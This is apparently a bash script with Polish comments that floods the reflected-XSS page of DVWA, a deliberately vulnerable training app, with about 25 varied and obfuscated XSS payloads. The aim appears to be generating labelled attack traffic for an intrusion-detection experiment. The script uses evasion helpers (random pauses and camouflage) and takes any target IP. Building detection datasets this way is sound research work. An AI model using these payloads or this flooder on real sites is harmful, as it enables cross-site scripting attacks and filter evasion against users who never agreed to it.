#!/usr/bin/env bash
#
# Generator żądań z payloadami XSS przeciw DVWA (klasa "Web Attack - XSS").
# Wysyła serie żądań HTTP z różnymi payloadami, żeby wygenerować ruch tego typu.
#
# Zróżnicowanie payloadów (wymóg eksperymentu): pula wykracza poza trywialne
# <script>alert(1)</script>. Są warianty z mieszaną wielkością liter, rozbijaniem
# tagów, różnymi handlerami zdarzeń oraz formy kodowane tego samego ładunku:
#   - encje HTML dziesiętne/szesnastkowe (&#60; / &#x3c;),
#   - procentowe kodowanie URL (%3Cscript%3E),
#   - String.fromCharCode(...) zamiast literału.
# DVWA (xss_r) odbija parametr 'name' w treści strony, więc różne payloady dają
# różną długość odpowiedzi (bajty bwd) - szerszy rozkład cech bajtowych w klasie.
#
# Użycie: bash xss_flood.sh <IP_OFIARY> "<COOKIE_DVWA>" [LICZBA_RUND]
set -uo pipefail

TARGET="${1:?Podaj IP ofiary}"
COOKIE="${2:-security=low; PHPSESSID=CHANGEME}"
ROUNDS="${3:-20}"
BASE="http://$TARGET/vulnerabilities/xss_r/"
DELAY="${DELAY:-0}"
pause() { [ "$DELAY" = "0" ] || sleep "$(awk -v d="$DELAY" -v r="$RANDOM" 'BEGIN{print d*(0.5+r/32767)}')"; }
pick() { local a=("$@"); echo "${a[RANDOM % ${#a[@]}]}"; }
source "$(dirname "$0")/evasion.sh"

PAYLOADS=(
  "<script>alert(1)</script>"
  "<script>alert(document.cookie)</script>"
  "\"><script>alert(1)</script>"
  "'><script>alert(String.fromCharCode(88,83,83))</script>"
  "<img src=x onerror=alert(1)>"
  "<img src=x onerror=alert(document.domain)>"
  "<svg onload=alert(1)>"
  "<svg/onload=alert(1)>"
  "<body onload=alert(1)>"
  "<video><source onerror=alert(1)>"
  "<details open ontoggle=alert(1)>"
  "<input autofocus onfocus=alert(1)>"
  "<marquee onstart=alert(1)>"
  "<iframe src=javascript:alert(1)>"
  "<a href=javascript:alert(1)>x</a>"
  "<ScRiPt>alert(1)</sCrIpT>"
  "<scr<script>ipt>alert(1)</script>"
  "<img SRC=x OnErRoR=alert(1)>"
  "&#60;script&#62;alert(1)&#60;/script&#62;"
  "&#x3c;img src=x onerror=alert(1)&#x3e;"
  "<img src=x onerror=&#97;lert(1)>"
  "%3Cscript%3Ealert(1)%3C/script%3E"
  "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
  "<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>"
  "<svg><script>alert&#40;1&#41;</script></svg>"
)

if [ "$SHORT" = "1" ]; then
  PAYLOADS=("<b>" "<i>x" "<u>a</u>" "<svg>" "'><" "<script>" "<a>" "<img>" "x<p>" "<br>")
fi

echo "[XSS] Wysylam payloady na $BASE (${ROUNDS} rund, pula ${#PAYLOADS[@]} payloadow, losowo)"
n=0
LOOP="${LOOP:-0}"
while :; do
  for _ in $(seq 1 "$ROUNDS"); do
    curl -s -G "$BASE" \
      --data-urlencode "name=$(pick "${PAYLOADS[@]}")" \
      -H "Cookie: $COOKIE" >/dev/null
    n=$((n+1)); ev_camo "$TARGET" "$COOKIE"; ev_pause
  done
  [ "$LOOP" = "1" ] || break
done
echo "[XSS] Wyslano $n zadan XSS."
